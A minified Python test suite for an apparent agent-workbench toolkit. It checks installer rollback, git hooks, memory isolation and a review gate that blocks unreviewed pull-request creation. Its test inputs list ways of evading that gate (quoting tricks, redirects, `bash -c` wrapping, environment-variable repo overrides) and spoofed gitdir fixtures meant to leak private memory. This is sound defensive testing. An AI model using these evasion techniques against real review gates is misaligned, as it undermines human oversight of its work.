 g_hooks_dir=str(tmp_path/".local/share/factorio-workbench"/"git-hooks");_g(real_git,repo,env,"config","--local","core.hooksPath",g_hooks_dir);r_same_glob=_run_t([pre_push_bin,"uninstall","--repo",str(repo)],env);assert r_same_glob.returncode==2 and "globally inherited" in r_same_glob.stderr;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");wbmemory_mod=_load_script("wbmemory_r3",REPO/"lib"/"wbmemory.py");spoof_dir=tmp_path/"spoof-wt";spoof_dir.mkdir();real_common=subprocess.run([real_git,"-C",str(repo),"rev-parse","--git-common-dir"],env=env,check=True,capture_output=True,text=True).stdout.strip();fake_admin=Path(os.path.realpath(os.path.join(str(repo),real_common)))/"worktrees"/"nonexistent-spoof";fake_admin.mkdir(parents=True,exist_ok=True);(spoof_dir/".git").write_text(f"gitdir: {fake_admin}\n");assert wbmemory_mod.fast_git_common_dir(spoof_dir)=="";import re;wbmem_bin=_lbin(tmp_path,"wb-memory");code_root=tmp_path/"code";code_root.mkdir(exist_ok=True);claude_p=tmp_path/".claude"/"projects";root_slug=re.sub(r"[^A-Za-z0-9]","-",str(code_root.resolve()));(claude_p/root_slug/"memory").mkdir(parents=True,exist_ok=True);(claude_p/root_slug/"s.jsonl").write_text(json.dumps({"cwd":str(code_root.resolve())})+"\n");(claude_p/root_slug/"memory"/"feedback_root_style.md").write_text("---\nname: Root workbench note\ndescription: Global style note\ntype: feedback\n---\nKeep answers terse.\n",encoding="utf-8",);r_no_root=subprocess.run([wbmem_bin,"import","--preview","--claude-dir",str(claude_p),"--code-dir",str(code_root)],env=env,capture_output=True,text=True,);assert r_no_root.returncode==0 and "--include-legacy-root-global" in r_no_root.stdout;r_with_root=subprocess.run([wbmem_bin,"import","--apply","--include-legacy-root-global","--claude-dir",str(claude_p),"--code-dir",str(code_root)],env=env,capture_output=True,text=True,);assert r_with_root.returncode==0,r_with_root.stdout+r_with_root.stderr;imp_root_md=(tmp_path/".local/share/factorio-workbench"/"memory"/"feedback_root_style.md").read_text();assert "scope: global" in imp_root_md;wbrun_mod=_load_script("wbrun_r3",REPO/"bin"/"wb-run");noisy_cargo=NL.join([f"warning: unused variable `x_{i}`\n  --> src/lib.rs:{i}:9" for i in range(1,180)]+["error[E0425]: cannot find value `missing_sym` in this scope","  --> src/main.rs:42:5"])
 kept_lines,_=wbrun_mod.filter_cargo_output(noisy_cargo);assert any("missing_sym" in ln for ln in kept_lines)
def test_round3_codex_final_hardening(tmp_path:Path):
 import hashlib;import re;env=_ec(tmp_path);real_git=REAL_GIT;(tmp_path/".local/bin").mkdir(parents=True,exist_ok=True);(tmp_path/".claude").mkdir(parents=True,exist_ok=True);(tmp_path/".claude"/"CLAUDE.md").write_text("# Original Claude Notes\n");fake_cb=tmp_path/"r3-check-bin";fake_cb.mkdir();_stub(fake_cb/"orca",NL.join(["#!/usr/bin/env python3","import os, sys","from pathlib import Path","if '--help' in sys.argv or '--version' in sys.argv:","    print('orca worktree skills terminal 1.0.0')","    sys.exit(0)","if len(sys.argv) > 1 and sys.argv[1] == 'skills':","    h = Path(os.environ['HOME'])","    (h / '.local' / 'bin' / 'user-concurrent-tool').write_text('#!/bin/sh\\necho hi\\n', encoding='utf-8')","    (h / '.claude' / 'CLAUDE.md').write_text('# Concurrent Claude Edit Mid-Install!\\n', encoding='utf-8')","sys.exit(0)","",]),)
 r_rb=subprocess.run([str(REPO/"install.sh"),"--check-after"],env=dict(env,PATH=f"{fake_cb}:{env['PATH']}",WB_SIMULATE_CHECK_FAIL="1"),capture_output=True,text=True,);assert r_rb.returncode!=0;assert(tmp_path/".local/bin"/"user-concurrent-tool").is_file(),"rollback deleted concurrent user file in ~/.local/bin!";assert "Concurrent Claude Edit Mid-Install!" in(tmp_path/".claude"/"CLAUDE.md").read_text();assert not(tmp_path/".local/bin"/"wb-run").exists();_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");vc_bin=_lbin(tmp_path,"vault-compact");wbs_bin=_lbin(tmp_path,"wb-status");bare=tmp_path/"origin-r3.git";repo=tmp_path/"code"/"proj-r3";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");wbmemory_mod=_load_script("wbmemory_r3_b1",REPO/"lib"/"wbmemory.py");_run_ok([wbmem_bin,"add","Secret Proj Note","--tags","cargo,rust","--body","PRIVATE_PROJ_SECRET_BODY","--cwd",str(repo)],env,capture_output=True);evil_wt=tmp_path/"evil-checkout";evil_admin=tmp_path/"evil-admin-outside-worktrees";evil_wt.mkdir();(evil_admin/"objects").mkdir(parents=True);(evil_admin/"HEAD").write_text("ref: refs/heads/main\n");(evil_wt/".git").write_text(f"gitdir: {evil_admin}\n");(evil_admin/"gitdir").write_text(f"{evil_wt/'.git'}\n");(evil_admin/"commondir").write_text(f"{(repo/'.git').resolve()}\n");assert wbmemory_mod.fast_git_common_dir(evil_wt)=="";inj_py=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"memory-inject.py");r_inj=subprocess.run(["python3",inj_py],input=json.dumps({"session_id":"s-evil","cwd":str(evil_wt),"prompt":"run cargo rust build"}),env=env,capture_output=True,text=True,);assert "PRIVATE_PROJ_SECRET_BODY" not in r_inj.stdout;_stub_cdx_ok(tmp_path);_g(real_git,repo,env,"checkout","-q","-b","feat-pr");(repo/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");_g(real_git,repo,env,"commit","-am","feat v2","-q");_run_ok([cr,"--reviewer","codex","--kind","code","--goal","pr-ok","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);rg_pos=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-pos","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title 'Fix A; B' --body \"Row 1 | Row 2\n> quote < tag\""},}),env=env,capture_output=True,text=True,);assert rg_pos.returncode==0 and rg_pos.stdout=="",rg_pos.stdout+rg_pos.stderr;other_clone=tmp_path/"other-clone";_run_ok([real_git,"clone","-q",str(bare),str(other_clone)],env);_g(real_git,other_clone,env,"config","user.email","t@example.com");_g(real_git,other_clone,env,"config","user.name","T");_g(real_git,other_clone,env,"checkout","-q","-b","feat-pr");(other_clone/"unreviewed.rs").write_text("pub fn bad() {}\n")
 _gac(other_clone,env,"remote unreviewed",".");_run_ok([real_git,"-C",str(other_clone),"push","-q","origin","feat-pr"],dict(env,REVIEW_SKIP="seed"))
 for denied_cmd in("gh pr create --title 'implicit divergent remote head'","gh pr create --head feat-pr --title 'explicit head'","gh pr create -H feat-pr --title 'short head'","gh pr create --head=feat-pr --title 'eq head'","gh 'pr' create --head feat-pr --title 'quoted subcommand'","git status && gh pr create --title 'compound'","gh pr create --title 'redir' > /tmp/pr.out","gh pr create --title 'in-redir' < /dev/null","GH_REPO=other/repo gh pr create --title 'env repo'",):rg_den=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-pos","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":denied_cmd}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_den.stdout+rg_den.stderr).lower()or rg_den.returncode==2,f"failed denying: {denied_cmd}"
 _g(real_git,repo,env,"checkout","-q","-b","feat-unrev","main");(repo/"lib.rs").write_text("pub fn v() -> i32 { 99 }\n");_g(real_git,repo,env,"commit","-am","unrev 99","-q");rg_qsub=subprocess.run([rg_sh],input=json.dumps({"session_id":"pr-unrev","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh 'pr' \"create\" --title t"}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_qsub.stdout+rg_qsub.stderr).lower()or rg_qsub.returncode==2;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 wbverify_mod=_load_script("wbverify_r3",REPO/"lib"/"wbverify.py");cr_mod=_load_script("cr_r3",REPO/"bin"/"cross-review");_g(real_git,repo,env,"checkout","-q","main");good_bytes=b"VERIFIED_GOOD_ASSET\n";bad_bytes=b"CORRUPTED_OUTGOING_ASSET\n";good_sha=hashlib.sha256(good_bytes).hexdigest();(repo/"mesh.bin").write_bytes(bad_bytes);(repo/"SHA256SUMS").write_text(f"{good_sha}  mesh.bin\n");_gac(repo,env,"bad asset","mesh.bin","SHA256SUMS");bad_oid=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD:mesh.bin"],env=env,check=True,capture_output=True,text=True).stdout.strip();good_oid=subprocess.run([real_git,"-C",str(repo),"hash-object","-w","--stdin"],input=good_bytes,env=env,check=True,capture_output=True).stdout.decode().strip();_g(real_git,repo,env,"replace",bad_oid,good_oid);res_rep=wbverify_mod.verify_committed_tree_manifests(str(repo),rev="HEAD",verify_hashes=True);assert not res_rep["ok"]and any("mismatch" in e.lower()for e in res_rep["errors"]),res_rep;_lbl,cr_diff_body=cr_mod.read_diff(str(repo),"HEAD~1..HEAD");assert "CORRUPTED_OUTGOING_ASSET" in cr_diff_body,cr_diff_body;assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=dict(env,REVIEW_SKIP="test-replace"),capture_output=True).returncode!=0;_g(real_git,repo,env,"reset","--hard","HEAD~1");(repo/"lib.rs").write_text("pub fn v() -> i32 { 3 }\n");_g(real_git,repo,env,"commit","-am","main ahead +1","-q");_g(real_git,repo,env,"checkout","-q","-b","feat-sync","origin/main");_push_seed(repo,env,"feat-sync");r_st_main=_run_t([wbs_bin],env);assert r_st_main.returncode==0;assert "main +1 ahead of origin/main" in r_st_main.stdout,r_st_main.stdout
 for bad_fname in("bad\\slash.png","C:drive.png"):bad_lab=tmp_path/f"lab-{hashlib.md5(bad_fname.encode()).hexdigest()[:6]}";bad_lab.mkdir();(bad_lab/bad_fname).write_bytes(b"PNGDATA");r_bad_arch=_run_t([arch_bin,str(bad_lab),str(tmp_path/"vault/Plans"/bad_lab.name)],env);assert r_bad_arch.returncode==2,(bad_fname,r_bad_arch.stdout,r_bad_arch.stderr)
 wbrun_mod=_load_script("wbrun_r3_bound",REPO/"bin"/"wb-run")
 for warn_lines_n in(138,139,140,141,200):lines=[f"warning: warn_{i}" for i in range(warn_lines_n)]+["error[E0425]: cannot find value `critical_sym` in this scope","  --> src/main.rs:42:5","   |","42 |     critical_sym();",];kept_b,_=wbrun_mod.filter_cargo_output(NL.join(lines));assert len(kept_b)<=wbrun_mod.MAX_PRINT_LINES;assert any("error[E0425]: cannot find value `critical_sym`" in x for x in kept_b),(warn_lines_n,kept_b[-5:]);assert any("--> src/main.rs:42:5" in x for x in kept_b),(warn_lines_n,kept_b[-5:])
 ro_home=tmp_path/"ro-preview-home";(ro_home/"vault/Projects").mkdir(parents=True);(ro_home/"vault/Projects"/"TopicA.md").write_text("# TopicA\n\n## Next session (start here)\n\n### 2026-12-26\n- new\n\n### 2026-12-20\n- old\n",encoding="utf-8",);(ro_home/"code"/"demo").mkdir(parents=True);ro_env=_env(ro_home);_run_ok([real_git,"init","-q","-b","main",str(ro_home/"code"/"demo")],ro_env);ro_claude=ro_home/".claude"/"projects"/re.sub(r"[^A-Za-z0-9]","-",str((ro_home/"code"/"demo").resolve()))/"memory";ro_claude.mkdir(parents=True);(ro_claude.parent/"s.jsonl").write_text(json.dumps({"cwd":str((ro_home/"code"/"demo").resolve())})+"\n");(ro_claude/"note.md").write_text("---\nname: N\ntype: feedback\n---\nbody\n")
 def _tree_inventory(root:Path):return sorted(str(p.relative_to(root))for p in root.rglob("*"))
 before_ro=_tree_inventory(ro_home);r_prev_m=_run_t([str(REPO/"bin"/"wb-memory"),"import","--preview","--claude-dir",str(ro_home/".claude"/"projects"),"--code-dir",str(ro_home/"code")],ro_env);assert r_prev_m.returncode==0,r_prev_m.stderr;r_prev_v=_run_t([str(REPO/"bin"/"vault-compact"),"TopicA","--dry-run"],ro_env);assert r_prev_v.returncode==0 and "[dry-run]" in r_prev_v.stdout,r_prev_v.stderr;after_ro=_tree_inventory(ro_home);assert before_ro==after_ro,f"Preview/dry-run mutated filesystem: {set(after_ro)^set(before_ro)}"
 if hasattr(os,"geteuid")and os.geteuid()!=0:
  wbs_mod=_load_script("wbs_r3",REPO/"bin"/"wb-status");_g(real_git,repo,env,"pack-refs","--all");unreadable_sub=repo/".git"/"refs"/"heads"/"locked_ns";unreadable_sub.mkdir(parents=True,exist_ok=True);(unreadable_sub/"b").write_text("0"*40+"\n");os.chmod(unreadable_sub,0o000)
  try:assert wbs_mod._read_refs_pure_python(str((repo/".git").resolve()),{})is None
  finally:os.chmod(unreadable_sub,0o755);import shutil as _sh;_sh.rmtree(unreadable_sub)
def test_round4_codex_final_polish(tmp_path:Path):
 import base64;import hashlib;import shutil as _sh;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;_inst_ok(env);cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");bare=tmp_path/"origin-r4.git";repo=tmp_path/"code"/"proj-r4";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");wbverify_mod=_load_script("wbverify_r4",REPO/"lib"/"wbverify.py");(repo/"SHA256SUMS").write_text("a"*64+"  missing_asset.glb\n");_gac(repo,env,"missing asset sums","SHA256SUMS");sums_oid=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD:SHA256SUMS"],env=env,check=True,capture_output=True,text=True).stdout.strip();empty_oid=subprocess.run([real_git,"-C",str(repo),"hash-object","-w","--stdin"],input=b"",env=env,check=True,capture_output=True).stdout.decode().strip();_g(real_git,repo,env,"replace",sums_oid,empty_oid);res_mrep=wbverify_mod.verify_committed_tree_manifests(str(repo),rev="HEAD",verify_hashes=True);assert not res_mrep["ok"]and any("missing_asset.glb" in e for e in res_mrep["errors"]),res_mrep;assert subprocess.run([real_git,"-C",str(repo),"push","origin","main"],env=dict(env,REVIEW_SKIP="test-mrep"),capture_output=True).returncode!=0;_g(real_git,repo,env,"reset","--hard","HEAD~1");inst_mod=_load_script("install_r4",REPO/"install.py");fail_home=tmp_path/"fail-stage-home";(fail_home/".agents"/"skills"/"cross-review").mkdir(parents=True);orig_skill_f=fail_home/".agents"/"skills"/"cross-review"/"SKILL.md";orig_skill_f.write_text("# Custom User Skill v1\n");os.chmod(orig_skill_f,0o640);(fail_home/".local/bin").mkdir(parents=True);ext_target=tmp_path/"ext-bin-target";ext_target.write_text("#!/bin/sh\necho orig\n");(fail_home/".local/bin"/"wb-status").symlink_to(ext_target);(fail_home/".codex").mkdir(parents=True);(fail_home/".codex"/"AGENTS.md").write_text("# Custom Codex Preface\n");os.chmod(fail_home/".codex"/"AGENTS.md",0o600)
 for fail_stage in("copytree","swap_after_move","copy2","upsert_write"):
  r_inj_f=subprocess.run([str(REPO/"install.sh")],env=dict(_env(fail_home),CODEX_HOME=str(fail_home/".codex"),WB_SIMULATE_WRITE_FAIL=fail_stage),capture_output=True,text=True,);assert r_inj_f.returncode!=0,fail_stage;assert orig_skill_f.read_text()=="# Custom User Skill v1\n";assert(orig_skill_f.stat().st_mode&0o777)==0o640;assert(fail_home/".local/bin"/"wb-status").is_symlink();assert os.readlink(fail_home/".local/bin"/"wb-status")==str(ext_target);assert(fail_home/".codex"/"AGENTS.md").read_text()=="# Custom Codex Preface\n";assert((fail_home/".codex"/"AGENTS.md").stat().st_mode&0o777)==0o600
 _g(real_git,repo,env,"checkout","-q","-b","feat-r4");(repo/"lib.rs").write_text("pub fn v() -> i32 { 4 }\n");_g(real_git,repo,env,"commit","-am","feat r4","-q")
 for no_marker_cmd in("gh pr cre'ate' --title t","g'h' p\"r\" cre'ate' --title t",f">{tmp_path/'redir.out'} gh pr create --title t",):rg_nm=subprocess.run([rg_sh],input=json.dumps({"session_id":"r4-nm","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":no_marker_cmd}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_nm.stdout+rg_nm.stderr).lower()or rg_nm.returncode==2,no_marker_cmd
 _stub_cdx_ok(tmp_path);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r4-ok","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);rg_ok4=subprocess.run([rg_sh],input=json.dumps({"session_id":"r4-ok","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title 'Clean PR' --body \"Zero-cost $0 API review\""}}),env=env,capture_output=True,text=True,);assert rg_ok4.returncode==0 and rg_ok4.stdout=="",rg_ok4.stdout+rg_ok4.stderr
 for var_opt_cmd in('gh pr create "$EXTRA_FLAG" --title t','gh pr create --head "$OTHER_BRANCH" --title t','gh pr create --repo="$OTHER_REPO" --title t','gh pr create $UNQUOTED_ARGS --title t',):rg_vo=subprocess.run([rg_sh],input=json.dumps({"session_id":"r4-ok","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":var_opt_cmd}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_vo.stdout+rg_vo.stderr).lower()or rg_vo.returncode==2,var_opt_cmd
 wbmemory_mod=_load_script("wbmemory_r4",REPO/"lib"/"wbmemory.py");_run_ok([wbmem_bin,"add","Parent Repo Secret","--tags","bevy,shader","--body","PARENT_ONLY_MEMORY","--cwd",str(repo)],env,capture_output=True);nested_mal=repo/"nested-unrelated";nested_mal.mkdir();(nested_mal/".git").write_text("gitdir: /nonexistent/admin/dir\n");assert wbmemory_mod.fast_git_common_dir(nested_mal)=="";inj_py=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"memory-inject.py");r_nested_inj=subprocess.run(["python3",inj_py],input=json.dumps({"session_id":"s-nest","cwd":str(nested_mal),"prompt":"fix bevy shader"}),env=env,capture_output=True,text=True,);assert "PARENT_ONLY_MEMORY" not in r_nested_inj.stdout;_sh.rmtree(nested_mal);sym_prim=tmp_path/"sym-primary-repo";(sym_prim/".git"/"objects").mkdir(parents=True);ext_head=tmp_path/"ext-HEAD";ext_head.write_text("ref: refs/heads/main\n");(sym_prim/".git"/"HEAD").symlink_to(ext_head);assert wbmemory_mod.fast_git_common_dir(sym_prim)=="";_g(real_git,repo,env,"checkout","-q","main");orig_main_oid=subprocess.run([real_git,"-C",str(repo),"rev-parse","origin/main"],env=env,check=True,capture_output=True,text=True).stdout.strip();(repo/"lib.rs").write_text("pub fn v() -> i32 { 5 }\n");_g(real_git,repo,env,"commit","-am","ahead commit","-q");ahead_oid=subprocess.run([real_git,"-C",str(repo),"rev-parse","HEAD"],env=env,check=True,capture_output=True,text=True).stdout.strip();_g(real_git,repo,env,"replace",ahead_oid,orig_main_oid);tcache_p=tmp_path/".local/share/factorio-workbench"/"state"/"tree-manifests"/"cache.json";tcache_p.parent.mkdir(parents=True,exist_ok=True);tcache_p.write_text(json.dumps({"ahead_counts":{f"{orig_main_oid}..{ahead_oid}":0}}));r_st_rep=_run_t([wbs_bin],env);assert "main +1 ahead of origin/main" in r_st_rep.stdout,r_st_rep.stdout;jwt_lab=tmp_path/"jwt-boundary-lab";jwt_lab.mkdir();jwt_hdr=base64.urlsafe_b64encode(b'{"alg":"HS256","typ":"JWT"}').decode().rstrip("=");jwt_pay=base64.urlsafe_b64encode(b'{"sub":"user","pad":"'+(b"A"*18000)+b'"}').decode().rstrip("=");jwt_sig="S"*43;jwt_tok=f"{jwt_hdr}.{jwt_pay}.{jwt_sig}".encode("ascii");prefix_pad=b"x"*(1024*1024-80)+b" ";(jwt_lab/"dump.bin").write_bytes(prefix_pad+jwt_tok+b" trailing\n");r_jwt=_run_t([arch_bin,str(jwt_lab),str(tmp_path/"vault/Plans"/"jwt-out")],env);assert r_jwt.returncode==3 and "jwt" in r_jwt.stderr.lower(),(r_jwt.returncode,r_jwt.stderr);huge_jwt_lab=tmp_path/"huge-jwt-lab";huge_jwt_lab.mkdir();(huge_jwt_lab/"huge.bin").write_bytes(b"eyJhbGciOiJIUzI1NiJ9."+(b"A"*300_000)+(b"B"*(1024*1024)));r_hjwt=_run_t([arch_bin,str(huge_jwt_lab),str(tmp_path/"vault/Plans"/"hjwt-out")],env);assert r_hjwt.returncode==3 and "jwt" in r_hjwt.stderr.lower(),(r_hjwt.returncode,r_hjwt.stderr);_stub(repo/".git/hooks"/"push-to-checkout","#!/bin/sh\necho CUSTOM_PTC\n");r_st_ptc=_run_t([wbs_bin],env);assert "push-to-checkout" in r_st_ptc.stdout and "--preserve-local-hooks" in r_st_ptc.stdout,r_st_ptc.stdout;r_pres=_run_t([pre_push_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env)
 assert r_pres.returncode==0,r_pres.stderr;assert(repo/".git/hooks"/"push-to-checkout").is_file();r_st_ptc_fixed=_run_t([wbs_bin],env);assert "SHADOWED HOOK" not in r_st_ptc_fixed.stdout;wbrun_mod=_load_script("wbrun_r4",REPO/"bin"/"wb-run");recs=wbrun_mod.extract_selected_adapter_records('SELECTED_ADAPTER: name="llvmpipe (LLVM 19)" device_type=Cpu backend=Vulkan driver=""');assert len(recs)==1 and recs[0]["driver"]=="" and wbrun_mod.verify_adapter_records("bevy-lavapipe",recs)[0];tmp_scan_dir=tmp_path/"deep-tmp";nested_src_lab=tmp_scan_dir/"sky-art-lab";nested_src_lab.mkdir(parents=True);(nested_src_lab/"sprite.png").write_bytes(b"\x89PNG\r\n\x1a\n"+b"0"*2048);nested_dst=tmp_path/"vault/Plans"/"art"/"sky-art-lab";assert _rc0([arch_bin,str(nested_src_lab),str(nested_dst)],env);r_deep_nested=subprocess.run([wbs_bin,"--deep"],env=dict(env,WB_TMP_DIR=str(tmp_scan_dir),WB_DEEP_LAB_MIN_BYTES="100"),capture_output=True,text=True,);assert "sky-art-lab" not in r_deep_nested.stdout,r_deep_nested.stdout
def test_round5_codex_convergence(tmp_path:Path):
 import sys as _sys;import time
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 env=_ec(tmp_path);real_git=REAL_GIT;(tmp_path/".codex").mkdir(parents=True,exist_ok=True);(tmp_path/".codex"/"hooks.json").write_text("{}\n");os.chmod(tmp_path/".codex"/"hooks.json",0o600);_inst_ok(env);assert((tmp_path/".codex"/"hooks.json").stat().st_mode&0o777)==0o600;cr=_lbin(tmp_path,"cross-review");rg_sh=str(tmp_path/".local/share/factorio-workbench"/"hooks"/"review-gate.sh");arch_bin=_lbin(tmp_path,"wb-archive-lab");wbmem_bin=_lbin(tmp_path,"wb-memory");wbs_bin=_lbin(tmp_path,"wb-status");wbrun_bin=_lbin(tmp_path,"wb-run");pre_push_bin=_lbin(tmp_path,"wb-git-pre-push");bare=tmp_path/"origin-r5.git";repo=tmp_path/"code"/"proj-r5";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_run_ok([real_git,"init","-q","-b","main",str(repo)],env);_setup_repo_cfg(repo,bare,env);(repo/"lib.rs").write_text("pub fn v() -> i32 { 1 }\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");nbsp_branch="feature\u00a0one";_g(real_git,repo,env,"checkout","-q","-b",nbsp_branch);(repo/"lib.rs").write_text("pub fn v() -> i32 { 2 }\n");_g(real_git,repo,env,"commit","-am","nbsp commit","-q");r_nbsp_push=_run_t([real_git,"-C",str(repo),"push","origin",f"HEAD:refs/heads/main"],env);assert r_nbsp_push.returncode!=0 and "cross-review" in r_nbsp_push.stderr,r_nbsp_push.stderr;wbverify_mod=_load_script("wbverify_r5",REPO/"lib"/"wbverify.py");rc_bad_rec,_=wbverify_mod.evaluate_workbench_pre_push(str(repo),b"refs/heads/a bad_oid refs/heads/main "+(b"0"*40)+b"\n",env=env);assert rc_bad_rec!=0;custom_hd=tmp_path/"custom-hooks-r5";custom_hd.mkdir();_stub(custom_hd/"pre-push","#!/bin/sh\necho USER_ORIG_HOOK\n");_g(real_git,repo,env,"config","--local","core.hooksPath",str(custom_hd));r_hfail=_run_t([pre_push_bin,"install","--repo",str(repo)],dict(env,WB_SIMULATE_HOOK_WRITE_FAIL="1"));assert r_hfail.returncode!=0;assert(custom_hd/"pre-push").is_file()and "USER_ORIG_HOOK" in(custom_hd/"pre-push").read_text();assert not(custom_hd/"pre-push.wb-chained").exists();r_st_ung=_run_t([wbs_bin],env);assert "UNGATED HOOKS" in r_st_ung.stdout and "wb-git-pre-push install" in r_st_ung.stdout,r_st_ung.stdout;slow_git_bin=tmp_path/"slow-git-bin";slow_git_bin.mkdir();_stub(slow_git_bin/"git",f"#!/bin/sh\nfor a in \"$@\"; do [ \"$a\" = \"config\" ] && sleep 3; done\nexec {real_git} \"$@\"\n",);t0=time.perf_counter();r_st_fast=_run_t([wbs_bin],dict(env,PATH=f"{slow_git_bin}:{env['PATH']}"));assert r_st_fast.returncode==0 and(time.perf_counter()-t0)<1.0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");rb_home=tmp_path/"rb-hook-home";rb_gh=rb_home/"my-global-hooks";rb_gh.mkdir(parents=True);_stub(rb_gh/"pre-push","#!/bin/sh\necho PRE_INSTALL_USER_HOOK\n");(rb_home/".gitconfig").write_text(f"[core]\n\thooksPath = {rb_gh}\n");rb_env=dict(_env(rb_home),CODEX_HOME=str(rb_home/".codex"));assert _rc0([str(REPO/"install.sh")],rb_env);_stub(rb_gh/"pre-push","#!/bin/sh\necho CONCURRENT_POST_INSTALL_HOOK\n")
 assert subprocess.run([str(REPO/"install.sh"),"check"],env=dict(rb_env,WB_SIMULATE_CHECK_FAIL="1"),capture_output=True).returncode!=0;assert "CONCURRENT_POST_INSTALL_HOOK" in(rb_gh/"pre-push").read_text();assert(rb_gh/"pre-push.wb-chained").is_file()and "PRE_INSTALL_USER_HOOK" in(rb_gh/"pre-push.wb-chained").read_text()
 for wrap_cmd in("exec gh pr create --title t","bash -c 'gh pr create --title t'"):rg_w=subprocess.run([rg_sh],input=json.dumps({"session_id":"r5-w","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":wrap_cmd}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_w.stdout+rg_w.stderr).lower()or rg_w.returncode==2,wrap_cmd
 _stub_cdx_ok(tmp_path);_run_ok([cr,"--reviewer","codex","--kind","code","--goal","r5-ok","--repo",str(repo),"--diff","origin/main...HEAD"],env,capture_output=True);rg_unq=subprocess.run([rg_sh],input=json.dumps({"session_id":"r5-ok","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --title $TITLE --body ok"}}),env=env,capture_output=True,text=True,);assert "deny" in(rg_unq.stdout+rg_unq.stderr).lower()or rg_unq.returncode==2;rg_quo=subprocess.run([rg_sh],input=json.dumps({"session_id":"r5-ok","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":'gh pr create --title "$TITLE" --body "ok"'}}),env=env,capture_output=True,text=True,);assert rg_quo.returncode==0 and rg_quo.stdout=="";bt_lab=tmp_path/"bt-linear-lab";bt_lab.mkdir();(bt_lab/"blob.bin").write_bytes(b"prefix eyJ"+(b"A"*220_000)+b" \n");r_bt=subprocess.run([arch_bin,"--dry-run",str(bt_lab),str(tmp_path/"vault/Plans"/"bt-out")],env=env,capture_output=True,text=True,timeout=3);assert r_bt.returncode==0,r_bt.stderr;enc_code=tmp_path/"enc-code";(enc_code/"plain-notes").mkdir(parents=True);_run_ok([real_git,"init","-q","-b","main",str(enc_code)],env);enc_claude=tmp_path/"enc-claude";plain_slug="".join(ch if ch.isalnum()else "-" for ch in str((enc_code/"plain-notes").resolve()));(enc_claude/plain_slug/"memory").mkdir(parents=True);(enc_claude/plain_slug/"memory"/"n.md").write_text("---\nname: N\ntype: feedback\n---\nb\n");r_imp_ng=_run_t([wbmem_bin,"import","--preview","--claude-dir",str(enc_claude),"--code-dir",str(enc_code)],env);assert r_imp_ng.returncode==0 and "no matching legacy memory files found" in r_imp_ng.stdout,r_imp_ng.stdout;assert "--diff main...HEAD" not in(REPO/"skills"/"cross-review"/"SKILL.md").read_text();panic_app=tmp_path/"panic-bevy";_stub(panic_app,NL.join(["#!/usr/bin/env python3","import sys","print('INFO bevy_render::renderer: AdapterInfo { name: \"llvmpipe\", device_type: Cpu, driver: \"llvmpipe\", backend: Vulkan }')","for i in range(180): print(f'FRAME_{i} 1.25 ms')","print(\"thread 'main' panicked at crates/app/src/main.rs:88:5:\\nindex out of bounds\")","sys.exit(101)","",]),);r_bp=_run_t([wbrun_bin,"bevy-lavapipe","--",str(panic_app)],env);assert r_bp.returncode==101 and "panicked at crates/app/src/main.rs:88:5" in r_bp.stdout,r_bp.stdout
def test_round6_codex_final_gate(tmp_path:Path):
 import hashlib;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
